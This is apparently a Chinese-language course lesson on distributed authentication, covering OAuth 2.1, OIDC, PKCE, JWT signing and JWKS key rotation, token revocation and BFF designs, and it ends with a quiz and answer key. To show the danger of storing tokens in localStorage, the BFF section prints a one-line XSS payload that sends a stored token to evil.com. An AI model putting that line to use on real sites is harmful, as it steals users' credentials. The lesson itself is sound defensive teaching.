# 第 106 堂：分散式身分認證與聯合登入（OAuth 2.1、OIDC、PKCE、JWT/JWK 與 Session 撤銷架構）

> **整體架構定位**：這堂課站在 **網路安全與 TLS 傳輸層（第 19 堂）**、**現代密碼學與 KMS/Passkeys（第 93 堂）**、**分散式快取與一致性雜湊（第 62 堂）**、**時鐘漂移（第 37 堂）** 以及 **授權與存取控制引擎 RBAC/ABAC/ReBAC（第 99 堂）** 的交匯處，補齊分散式系統入口最關鍵的一塊拼圖：**「當你的系統拆成多個微服務、前端 SPA、手機 App，甚至要串接 Google 登入或 MyInvois 等外部 API 時，怎麼在不傳遞密碼的前提下安全地確認『你是誰（AuthN）』，同時兼顧水平擴展效能與即時撤銷（登出／離職秒踢）？」**

---

## 一、先分清楚三個常混為一談的概念

很多人剛接手登入系統時，會把 **AuthN**、**AuthZ**、**OAuth 2.1**、**OIDC**、**JWT** 全部攪在一起。用最白話的方式拆開：

| 名詞 | 回答的問題 | 本質 |
| --- | --- | --- |
| **AuthN（Authentication，身分認證）** | 你是誰？ | 確認登入者是不是宣稱的那個人（例如帳號密碼、Passkey、Google 登入） |
| **AuthZ（Authorization，授權）** | 你能做什麼？ | 決定某個身分能不能讀某張發票、刪某份檔案（見第 99 堂 RBAC / ABAC / ReBAC） |
| **OAuth 2.1** | 你允不允許這個 App 代你操作某項資源？ | **授權委託協定（Delegated Authorization）**，發放的是 **Access Token** |
| **OIDC（OpenID Connect）** | 剛剛登入的這個人到底是誰？ | 架在 OAuth 2.1 之上的**標準化身分層**，多發一張 **ID Token** 與 UserInfo 端點 |
| **JWT（JSON Web Token）** | 憑證要怎麼打包格式？ | 一種**緊湊、自包含、可驗簽的資料格式**，不是協定本身 |

### 為什麼 OAuth 2.0 還不夠，需要 OAuth 2.1？

早期沒有 OAuth 時，第三方記帳軟體想讀你的 Gmail，只能叫你直接輸入 Gmail 帳號密碼——結果密碼外洩、無法限制權限、想撤銷只能整組改密碼。

OAuth 2.0 解決了「發一張有時效、有限定範圍（`scope`）的通行證」，但因為 2012 年標準寫得太寬鬆，保留了許多後來證明很容易寫出漏洞的舊模式。**OAuth 2.1** 是把過去十多年的最佳實踐收斂成單一規範：

1. **廢除 Implicit Flow（`response_type=token`）**：禁止授權伺服器直接把 Access Token 放在瀏覽器 URL fragment（`#access_token=...`）裡回傳，因為容易從瀏覽器歷史紀錄、Referrer 或 XSS 洩漏。
2. **廢除密碼模式（ROPC，`grant_type=password`）**：用戶端 App 不該直接摸到使用者的明文密碼。
3. **全面強制 PKCE**：不只是手機 App / SPA，連後端 Confidential Client 也應使用 PKCE，徹底堵死授權碼攔截攻擊。
4. **精確比對 `redirect_uri`**：必須逐字元完全一致（禁止萬用字元或模糊前綴匹配），防止 Open Redirect 把授權碼導去攻擊者網站。
5. **Refresh Token 必須受保護**：對公開用戶端（Public Client）要求 **Refresh Token Rotation（輪替）** 或 **Sender-Constrained（綁定金鑰，如 DPoP / mTLS）**。

而 **OIDC** 就是在 OAuth 2.1 上補三個標準約定：
- 請求時加上 `scope=openid profile email`
- 授權伺服器多回傳一張簽章過的 **`id_token`**（JWT，專門告訴你的 App「這個人是誰、什麼時候登入的」）
- 提供統一的探索文件 **`/.well-known/openid-configuration`**，讓你的 C# 或 Go 服務自動拿到授權端點、Token 端點與 **JWKS 公鑰網址**。

---

## 二、核心流程：Authorization Code Flow + PKCE（含 OIDC）

這套流程之所以設計成「繞一大圈」，關鍵在於切開兩個通道：
- **Front-Channel（瀏覽器跳轉）**：走使用者裝置、瀏覽器歷史與網址列，**本質上不可信**，只能傳遞「一次性、極短命、沒單獨價值」的 **Authorization Code**。
- **Back-Channel（伺服器對伺服器 HTTPS POST）**：不經過瀏覽器，直接驗證 Client 憑證與 **`code_verifier`**，用來換取真正的 Access Token、ID Token 與 Refresh Token。

~~~mermaid
sequenceDiagram
    participant U as 瀏覽器或 SPA
    participant B as BFF 後端服務
    participant A as 授權伺服器 IdP
    participant R as 業務資源 API

    U->>B: 1. 點擊使用 Google 登入
    Note over B: 產生隨機 state、nonce、code_verifier<br/>計算 code_challenge = SHA256(code_verifier)
    B-->>U: 2. 302 導向 IdP /authorize<br/>附帶 code_challenge、state、nonce
    U->>A: 3. 使用者完成登入與同意授權
    A-->>U: 4. 302 導回 callback?code=ABC&state=XYZ
    U->>B: 5. 轉交 code 與 state
    Note over B: 驗證 state 與 Session 相符（防 CSRF）
    B->>A: 6. Back-Channel POST /token<br/>帶 code、code_verifier、client_secret
    Note over A: 確認 SHA256(code_verifier) == code_challenge<br/>且 code 未使用與未過期
    A-->>B: 7. 回傳 id_token、access_token、refresh_token
    Note over B: 用 JWKS 公鑰驗簽 id_token<br/>校驗 iss、aud、exp、nonce
    B-->>U: 8. 發送 HttpOnly Secure SameSite Session Cookie
    U->>B: 9. 呼叫業務功能 /api/invoices
    B->>R: 10. 附上 Authorization Bearer access_token
    R-->>B: 11. 驗簽通過並回傳資料
~~~

### 三個看起來很像、其實各守一道門的隨機值

很多人實作時會漏掉其中一兩個，記住它們各自防什麼攻擊：

1. **`state`（防 Login CSRF）**
   - 如果沒有 `state`，攻擊者可以用**自己的帳號**完成登入、拿到 callback URL（含攻擊者的 `code`），再騙受害者點擊該連結。受害者瀏覽器就會被默默登入成「攻擊者的帳號」，接著受害者輸入的信用卡號或發票資料反而寫進攻擊者帳戶裡！
   - 驗證方式：發起登入時把 `state` 存進當前瀏覽器的短命 HttpOnly Cookie，callback 回來時比對完全一致才繼續。

2. **`nonce`（防 ID Token 重放攻擊）**
   - 綁定在授權請求與 IdP 簽出來的 `id_token` payload 裡，確保你收到的這張 `id_token` 正是「**這一次登入流程**」觸發產生的，不是攻擊者拿舊的 `id_token` 塞給你的。

3. **`code_verifier` + `code_challenge`（PKCE，防授權碼攔截攻擊）**
   - 假設手機上裝了一支惡意 App，註冊了跟正版 App 一樣的自訂 URI Scheme（例如 `myapp://callback`）。當系統把 `code` 導回手機時，惡意 App 搶先攔走了 `code`。
   - **沒有 PKCE**：惡意 App 拿 `code` 去換 token，因為手機 App（Public Client）沒辦法安全藏 `client_secret`，IdP 只能乖乖發 token 給駭客。
   - **有了 PKCE**：
     - 步驟 1：正版 App 在記憶體生成高熵隨機字串 `code_verifier`（43～128 字元），並算出單向雜湊 `code_challenge = BASE64URL(SHA256(code_verifier))`。
     - 步驟 2：只把 `code_challenge` 送到 IdP（雜湊值無法反推原文）。
     - 步驟 6：換 token 時必須交出原本的 `code_verifier`。IdP 重算一次 SHA-256，吻合才發 token。惡意 App 雖然攔到了 `code`，但它手上**沒有 `code_verifier`**，偷了也是廢紙。

---

## 三、JWT 結構、非對稱簽章與 JWKS 金鑰輪替

拿到了 JWT（例如 Access Token 或 ID Token），外觀長得像三段用小數點 `.` 隔開的字串：

```text
eyJhbGciOiJSUzI1NiIsImtpZCI6ImtleS0yMDI2LTEyIiwidHlwIjoiSldUIn0
.
eyJpc3MiOiJodHRwczovL2F1dGguZXhhbXBsZS5jb20iLCJzdWIiOiJ1c2VyLTQyaSIsImF1ZCI6Imludm9pY2UtYXBpIiwiZXhwIjoxNzk4MjE1NjAwLCJzY29wZSI6Imludm9pY2U6cmVhZCJ9
.
<Signature Bytes>
```

### 鐵律一：預設的 JWT 是「簽章（JWS）」，不是「加密（JWE）」

前面兩段（`Header` 和 `Payload`）只是 **Base64URL 編碼**，任何人貼到終端機或網站一秒就能看光原文。簽章保證的是**完整性與來源真實性（沒被竄改、確實是 IdP 簽的）**，不是保密性。
- **絕對不要**把密碼、身分證號、稅號機密、銀行卡號、完整病歷塞進 JWT Payload。
- 若真的需要隱藏 Payload 內容，才使用 **JWE（加密）** 或乾脆只放一個不透明的 `sub` ID，真正敏感資料由後端查資料庫。

### 鐵律二：微服務架構選 RS256 / ES256 / EdDSA，不要共用 HS256 對稱密鑰

- **HS256（對稱 HMAC）**：簽發者和**每一個驗證端**都必須持有**同一把 Secret**。如果你有 30 個微服務都拿得到 Secret，代表任何一個被入侵的邊緣服務，都能**偽造出超級管理員的 JWT**！而且換鑰時 30 個服務得一起重啟協調。
- **RS256 / ES256 / EdDSA（非對稱簽章）**：
  - 只有 **IdP 授權伺服器** 握有**私鑰（Private Key，通常放在 KMS / HSM 裡）**負責簽發。
  - 所有業務 API（C#、Go、API Gateway）只需要拉取公開的 **JWKS（JSON Web Key Set）公鑰**來驗簽。就算某個小服務被駭，攻擊者拿到的也只是公鑰，完全無法偽造 token。
  - 實務效能小提示：**ES256（ECDSA P-256）或 EdDSA（Ed25519）** 的簽章長度比 RS256（RSA 2048-bit）短得多、簽發與驗簽也更省 CPU，適合高 QPS 的 Gateway。

### 不停機換鑰：JWKS 與 `kid` 三階段輪替

每個 JWT 的 Header 都有一個 **`kid`（Key ID）**，指向 JWKS 端點（例如 `/.well-known/jwks.json`）裡的哪一把公鑰。平滑輪替一定分三步：

~~~mermaid
flowchart LR
    S1["階段 1: 預告新公鑰<br/>JWKS = [key-old, key-new]<br/>IdP 仍用 key-old 簽章"] --> S2["階段 2: 切換簽發<br/>JWKS = [key-old, key-new]<br/>IdP 改用 key-new 簽章"]
    S2 --> S3["階段 3: 下架舊公鑰<br/>等舊 Token 全部過期後<br/>JWKS = [key-new]"]
    S2 -.->|"API 快取沒有 key-new"| S4["觸發限流後重抓 JWKS<br/>避免未知 kid 打爆 IdP"]
~~~

**工程踩雷點（Cache Stampede）**：
如果你的 Go/C# 服務寫成「只要看到快取裡找不到的 `kid`，就立刻打一次 IdP 的 JWKS HTTP 端點」，攻擊者只要每秒送 10,000 筆隨機亂編 `kid` 的假 JWT，就能把你的 IdP 當場打成 DDoS！
解法：
- **強制冷卻時間（Cooldown / Rate Limit）**：例如每 30～60 秒最多重新拉取一次 JWKS，且使用 `singleflight` 合併併發請求。
- **永遠保留 `iss`（簽發者）、`aud`（對象）、`exp`（過期）、`nbf`（生效）與明確的允許演算法清單**（如只允許 `RS256`）。
- 預留少量 **Clock Skew（時鐘誤差容忍，通常 30～120 秒）**——連結第 37 堂，分散式節點就算跑 NTP 也可能有數百毫秒到數秒誤差，完全不留容忍值會造成跨機偶發 401。

### C# 與 Go 的驗簽實務對照

在 **C#（ASP.NET Core）** 裡，內建 Middleware 會自動抓 Discovery 文件、快取 JWKS 並處理輪替：

```csharp
builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(options =>
    {
        options.Authority = "https://auth.example.com";
        options.Audience = "invoice-api"; // 必填！防止 A 服務的 token 拿來打 B 服務
        options.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidateAudience = true,
            ValidateLifetime = true,
            ValidateIssuerSigningKey = true,
            ValidAlgorithms = new[] { SecurityAlgorithms.EcdsaSha256, SecurityAlgorithms.RsaSha256 },
            ClockSkew = TimeSpan.FromSeconds(30) // 預設是 5 分鐘，通常太長，收緊到 30 秒較安全
        };
    });
```

> 注意 ASP.NET Core 預設的 `ClockSkew` 高達 **5 分鐘**！如果你發了壽命 5 分鐘的短命 Access Token，忘了調小 `ClockSkew` 就等於實際可用 10 分鐘。

在 **Go** 裡，通常搭配 `coreos/go-oidc`（或 `MicahParks/keyfunc`）加上標準 Context Timeout 與 `aud` 檢查：

```go
provider, err := oidc.NewProvider(ctx, "https://auth.example.com")
verifier := provider.Verifier(&oidc.Config{
    ClientID:             "invoice-api", // 驗證 aud
    SupportedSigningAlgs: []string{oidc.ES256, oidc.RS256},
})
idToken, err := verifier.Verify(r.Context(), rawToken)
```

---

## 四、分散式最痛的難題：無狀態 JWT 怎麼「立刻登出／秒踢人」？

這是面試與架構評審最愛問的經典取捨：
- **純無狀態 JWT**：驗簽完全不查資料庫或 Redis，延遲 < 0.1 ms，就算 IdP 暫時掛掉 5 分鐘，已登入用戶的 API 呼叫依然正常。但代價是——**簽出去的 Token 在過期前就像潑出去的水，你無法單方面收回**！員工離職、帳號被盜、管理員降權，如果 Token 效期是一天，攻擊者還能爽打一整天 API。
- **純有狀態 Session**：每次請求都查 DB/Redis，登出只要刪一筆 key 立刻生效；但代價是 Redis 成為熱點與單點依賴。

實務上很少走兩個極端，而是依照安全等級選擇四種混合架構之一：

| 方案 | 撤銷生效時間 | 每次 API 額外開銷 | 故障影響 | 適用場景 |
| --- | --- | --- | --- | --- |
| **1. 短命 Access Token (5–15 分) + Refresh Token Rotation** | 最多等 Access Token 過期 | **0（純無狀態）** | 續約時依賴 IdP | 大多數 SaaS 與微服務 |
| **2. 短命 JWT + Redis `jti` 黑名單** | **毫秒級即時** | 1 次 Redis GET（通常 < 1 ms，只存被撤銷或登出的少量 key） | Redis 掛掉時決定 Fail-Open 或 Fail-Closed | 需要立即踢除特定裝置／帳號 |
| **3. User `token_version`（紀元號）快取** | 幾秒內 | 1 次 Redis 讀或本地微快取 | 若把使用者權限整個踢掉，所有裝置一起登出 | 修改密碼、離職、租戶停權 |
| **4. BFF + HttpOnly Cookie + Server Session** | **毫秒級即時** | 瀏覽器只認 Cookie，BFF 管 Token | BFF 可統一控制與遮蔽敏感 Token | **高安全網頁（金融、ERP、醫療 DICOM 平台）** |

### 進階機制：Refresh Token Rotation + 重用偵測（Reuse Detection）

短命 Access Token（例如 10 分鐘）能縮小攻擊窗口，但使用者不想每 10 分鐘重打一次密碼，所以會發長命的 **Refresh Token**（例如 7 天或 30 天）放在後端資料庫／安全 Cookie。

為了防止 Refresh Token 外洩後被無限續命，業界標準做法是 **Token Family（家族）+ 輪替**：
1. 登入時建立一個 `family_id = F1`，發出 `RT_1`。
2. 用戶端拿 `RT_1` 來換新 Access Token 時，IdP **立刻把 `RT_1` 標記為已使用**，並發出新的 `RT_2`（一樣屬於 `F1`）。
3. **關鍵警報**：如果不久後**有人又拿已經用過的 `RT_1` 來換 Token**：
   - 這代表要嘛駭客偷走了 `RT_1` 搶在用戶之前用了，要嘛用戶之後拿舊的來用——無論哪種情況，**這條 `RT` 已經外洩**！
   - IdP 立刻把整個 **`family_id = F1` 家族的所有 Refresh Token 全部作廢**，強迫雙方重新登入（並發安全通知信給使用者）。

> **實務小陷阱（網路斷線重試 & 多分頁競態）**：前端兩個分頁同時發現 Access Token 過期、一起送出 `RT_1` 時，第二個分頁會看起來像「重用攻擊」而把使用者踢出去！解法有兩種：① 前端／BFF 層用 **Lock / Mutex** 序列化同一 Session 的 Refresh；② IdP 給予極短的 **Grace Window（例如 10～30 秒內回傳同一組新 Token）**，兼顧體驗與安全。

### 為什麼高安全網頁系統都推崇 BFF（Backend-for-Frontend）？

把 Access Token 或 Refresh Token 放在瀏覽器的 `localStorage` 裡，只要網頁中了任何一個第三方 JS 套件的 **XSS 漏洞**，攻擊者一行 `fetch("https://evil.com?t=" + localStorage.getItem("token"))` 就能把憑證整把偷走，而且還能直接拿著它在異地繼續打你的 API。

**BFF 架構**把瀏覽器當成「完全不可信的終端」，改讓伺服器端代理所有 Token：

~~~mermaid
flowchart TB
    SPA["瀏覽器 SPA<br/>只持有 HttpOnly Secure SameSite Cookie<br/>完全摸不到 JWT"] -->|"Cookie"| BFF["BFF 閘道或後端<br/>C# YARP 或 Go Proxy"]
    BFF -->|"查或存 Session 與 Tokens"| Redis["Redis Session Store<br/>支援毫秒級登出與撤銷"]
    BFF -.->|"過期時在後端執行 Refresh"| IdP["授權伺服器 IdP<br/>OAuth 2.1 + OIDC"]
    BFF -->|"附上短期 Authorization Bearer JWT"| API1["微服務 A: 發票 API"]
    BFF -->|"附上短期 Authorization Bearer JWT"| API2["微服務 B: DICOM 影像 API"]
    API1 -.->|"本地 JWKS 快取無狀態驗簽"| API1
    API2 -.->|"本地 JWKS 快取無狀態驗簽"| API2
~~~

這種分層的甜頭在於：
- **對外（瀏覽器）**：零 Token 暴露在 JS，XSS 無法直接偷走長期憑證；Cookie 配上 `HttpOnly; Secure; SameSite=Lax` 擋掉大多數常見竊取與 CSRF。
- **對內（微服務叢集）**：依然享有純無狀態 JWT 驗簽的高效能，不用每個內部 RPC 都再去撞 Session DB。

---

## 五、服務對服務（M2M）與雲端實務：告別寫死在 Env 裡的長效密鑰

人類登入用 Authorization Code + PKCE，那沒有瀏覽器的 **Cron Job、Docker 容器、CI/CD Pipeline、或後端串接外部 API（例如 MyInvois）** 呢？

### 1. OAuth 2.1 Client Credentials Flow（串接外部政府或夥伴 API）

以串接 **MyInvois / 企業 ERP 外部 API** 為例，你的後端會拿 `client_id` + `client_secret`（或 mTLS 憑證）去換取 Access Token。寫起來很簡單，但生產環境一定要做對三件事：
- **記憶體／Redis 快取 Token**：不要每次送發票都先打一次 `/token`（容易撞上 Rate Limit 又拖慢延遲）。
- **提早刷新緩衝（Early Refresh Buffer）**：例如 Token 壽命 3600 秒，在剩餘 **60～120 秒** 時就視為過期重取，避免剛好在網路傳輸途中的 100 ms 內過期導致 401。
- **Singleflight / Mutex 防驚群**：當高併發 200 筆請求同時發現 Token 過期，只讓**第一個 goroutine / SemaphoreSlim 請求**去打 `/token`，其餘 199 個等它拿回新 Token 共用。

### 2. Workload Identity Federation（CI/CD 與雲端無密鑰認證）

過去我們在 GitHub Actions 佈署 Azure / GCP / Docker 映像時，常把一組永不過期的 Service Account JSON Key 貼在 GitHub Secrets 裡——萬一外洩非常可怕。

現代雲端標準的做法就是 **OIDC 聯合身分認證（Federation）**：
1. GitHub Actions 執行時，GitHub 自己的 IdP 會發一張**極短命的 JWT**，Payload 裡寫清楚 `repo`、`branch`、`environment`（例如只允許 `zhijian090195/my-app` 的 `master` 分支）。
2. Action 把這張 JWT 交給 **GCP STS / AWS STS / Azure Entra ID**。
3. 雲端平台去 GitHub 的公開 **JWKS 端點**驗簽，確認信任規則符合（repo 與 branch 完全對上），再發給這個 Job 一組 **15 分鐘就失效的臨時雲端憑證**。
4. 整個過程**零靜態金鑰、零人工輪替**。

---

## 六、上線前必看的五個 Auth 安全檢查點

1. **演算法鎖死**：驗簽時明確指定允許的 `ValidAlgorithms`（例如只收 `ES256` 或 `RS256`），杜絕 `alg: none` 以及「把公鑰當 HS256 Secret 騙過驗簽」的演算法混淆攻擊（Algorithm Confusion）。
2. **必驗 `aud`（Audience）**：如果你同一個 IdP 底下掛了「內部管理後台 API」跟「一般客戶端 App API」，忘了驗 `aud` 會讓一般使用者拿自己的有效 Token 直接打進管理後台（Cross-Service Token Confusion）。
3. **別把長命 Token 放 `localStorage`**：網頁端優先採 **BFF + HttpOnly Cookie**，手機 App 則放系統安全儲存區（iOS Keychain / Android Keystore）。
4. **注意授權與認證分離（AuthN ≠ AuthZ）**：就算 JWT 裡塞了 `roles` 或 `tenant_id`，也別在裡面塞幾百個細粒度權限（既讓 Header 膨脹，又無法即時撤銷）。JWT 只證明身分與基礎邊界，細粒度權限交給第 99 堂的 RBAC/ReBAC 引擎或 DB RLS（第 98 堂）。
5. **敏感操作做 Step-Up Auth**：改綁銀行帳號、開立大額金流、匯出所有客戶資料時，檢查 JWT 裡的 `auth_time`（距離上次強認證是否超過 5 分鐘）或 `amr`（是否經過 MFA / Passkey），必要時要求重新驗證一次。

---

## 七、小測驗（共 3 題，答案將於第 107 堂開頭公布）

1. **PKCE、`state` 與 `nonce` 的防守邊界**：
   - (a) 為什麼在 OAuth 2.1 裡，即使你的客戶端是「沒辦法藏 `client_secret`」的手機 App 或 SPA，只要加上 **PKCE** 就能擋住授權碼攔截攻擊？請用白話寫出 `code_verifier` 與 `code_challenge` 在兩次請求中的流向。
   - (b) 如果工程師有做 PKCE，卻把 **`state`** 參數省掉了，網站還可能遭受什麼攻擊？這個攻擊跟 **`nonce`** 擋的攻擊有什麼差別？

2. **JWT 驗簽、金鑰輪替與「假 `kid` 攻擊」**：
   - (a) 在有 20 個微服務的分散式系統中，為什麼應該用 **RS256 / ES256** 搭配 **JWKS**，而不是讓 20 個服務共用一把 **HS256** secret？又 **JWKS 三階段輪替** 的順序為何（為什麼不能直接刪舊公鑰、立刻換新私鑰）？
   - (b) 某工程師在 Go API 裡寫了：「只要收到的 JWT `kid` 不在本地快取，就立刻打 IdP 的 `/.well-known/jwks.json` 重新拉取」。這段程式碼上線後有什麼風險？怎麼修？

3. **撤銷架構與實務選型（連結 BFF 與外部 API）**：
   - (a) 你替一家企業開發一套財務／醫療 SaaS（含網頁版與背景排程），安全稽核提出兩個要求：① **不能把任何 Access / Refresh Token 放進瀏覽器 `localStorage`**；② **管理員按下「停用員工帳號」後，必須在 5 秒內徹底阻斷該員工的所有 API 操作**。請設計出你的認證架構（說明瀏覽器端、BFF、Redis、微服務之間怎麼分工，以及 Refresh Token 若被竊取怎麼透過 **Rotation + Reuse Detection** 止損）。
   - (b) 你後端用 `client_credentials` 串接 **MyInvois**（Token 效期 1 小時），某天凌晨 100 筆批次發票同時湧入、剛好遇上 Token 到期，結果瞬間打出 100 次 `/token` 請求被對方 Rate Limit 擋下。除了「把 Token 存起來」之外，還需要補上哪兩個保護機制？

<details><summary>參考答案</summary>

1. **PKCE、`state` 與 `nonce` 的防守邊界**：
   - **(a)** **PKCE** 把「發起登入」跟「拿授權碼換 Token」兩步綁定在一起：
     1. 發起登入（Front-Channel）時，用戶端在本地隨機產生高熵字串 `code_verifier`（絕不送出），只將其單向雜湊 `code_challenge = BASE64URL(SHA256(code_verifier))` 帶給 IdP，IdP 把這組 challenge 暫存並綁定在即將核發的 `code` 上。
     2. 換 Token（Back-Channel）時，用戶端必須交出原本的明文 `code_verifier`；IdP 重算一次 SHA-256 並比對相符才發 Token。就算惡意 App 搶先攔走了 `code`，由於雜湊不可逆且它手上沒有 `code_verifier`，就無法兌換 Token。
   - **(b)** 省掉 **`state`** 會暴露於 **Login CSRF（登入跨站偽造）**：攻擊者先用自己的帳號拿到合法的 `code`，再把 callback 連結騙給受害者點擊，使受害者的瀏覽器被默默登入成攻擊者帳號（受害者後續輸入的敏感資料會流進攻擊者帳戶）。而 **`nonce`** 則放在 **`id_token`** 內部，用來把這張 `id_token` 綁定到「本次登入請求」，防止攻擊者拿舊的、攔截到的 `id_token` 進行 **重放攻擊（Replay Attack）**。

2. **JWT 驗簽、金鑰輪替與「假 `kid` 攻擊」**：
   - **(a)** 使用 **HS256** 時，每個微服務都必須持有同一把對稱密鑰，只要**任一個邊緣服務**被入侵，攻擊者就能偽造任意身分的 Token（含管理員）；換鑰時還得同步重啟 20 個服務。改用 **RS256 / ES256** 後，只有 IdP 持有私鑰簽章，其餘 20 個服務只需要拿公開的 JWKS 公鑰驗簽，最小化洩漏半徑。
     **三階段輪替**：① 先把新公鑰加入 JWKS（保留舊公鑰，IdP 仍用舊私鑰簽）；② 等各地快取涵蓋新公鑰後，IdP 切換用新私鑰簽章；③ 等所有舊私鑰簽發的 Token **都已過期**後，才把舊公鑰從 JWKS 移除。若直接刪舊換新，會導致快取未更新的服務瞬間驗簽失敗、所有現役用戶全部被誤判 401。
   - **(b)** **風險**：攻擊者可以海量發送隨機亂編 `kid` 的假 JWT，讓每個請求都觸發回源打 IdP 的 JWKS 端點，造成 **Cache Stampede / 放大 DoS**，把核心 IdP 打掛。
     **修法**：對 JWKS 重抓加上 **冷卻時間／限流（Cooldown / Rate Limit，例如每 30～60 秒最多回源一次）**，並用 **`singleflight`** 合併同時進來的刷新請求；冷卻期內遇未知 `kid` 直接拒絕驗簽回 401。

3. **撤銷架構與實務選型（連結 BFF 與外部 API）**：
   - **(a)** **架構分工**：
     - 瀏覽器 SPA 完全不碰 JWT，只持有 **`HttpOnly; Secure; SameSite=Lax` Session Cookie**。
     - **BFF（Backend-for-Frontend）** 接收 Cookie、在 **Redis** 查閱對應的 Session 與 Tokens（Access + Refresh Token 都安全存在伺服器端）。停用員工帳號時，管理端直接刪除／標記該使用者的 Redis Session（或拉高 `token_version`），**BFF 端毫秒級就擋掉後續請求**，輕鬆滿足 5 秒內撤銷要求。
     - 若某些內部呼叫或直連 API 需要立即攔截尚未過期的短期 JWT（如 5–10 分鐘效期），可在 Gateway / 關鍵 API 加上一層輕量的 **Redis `jti` 黑名單或 `token_version` 檢查**（平衡效能與 5 秒硬指標）。
     - **Refresh Token Rotation + Reuse Detection**：每次 Refresh 都作廢舊 RT 並核發同 `family_id` 的新 RT。一旦偵測到已使用的舊 RT 被第二次提交，視為 Token 遭竊，立即撤銷整個 `family_id` 家族並強制重新登入（同時 BFF 以 Mutex 序列化同一 Session 的刷新，避免自己撞到競態誤殺）。
   - **(b)** 兩個關鍵保護機制：
     1. **提早刷新緩衝（Early Refresh Buffer）**：例如 Token 效期 3600 秒，在到期前 **60～120 秒** 就判定該換新，避免邊界時間點請求飛在路上過期而觸發大量 401 重試。
     2. **Singleflight / Mutex（如 Go `golang.org/x/sync/singleflight` 或 C# `SemaphoreSlim`）**：當 100 筆請求同時發現快取 Token 過期，只放行 **1 個** 請求去呼叫 `/token`，其餘 99 個等待並共用這一次拿回的新 Token（double-checked locking：拿到鎖後先再檢查一次快取是否已被別人更新）。

</details>
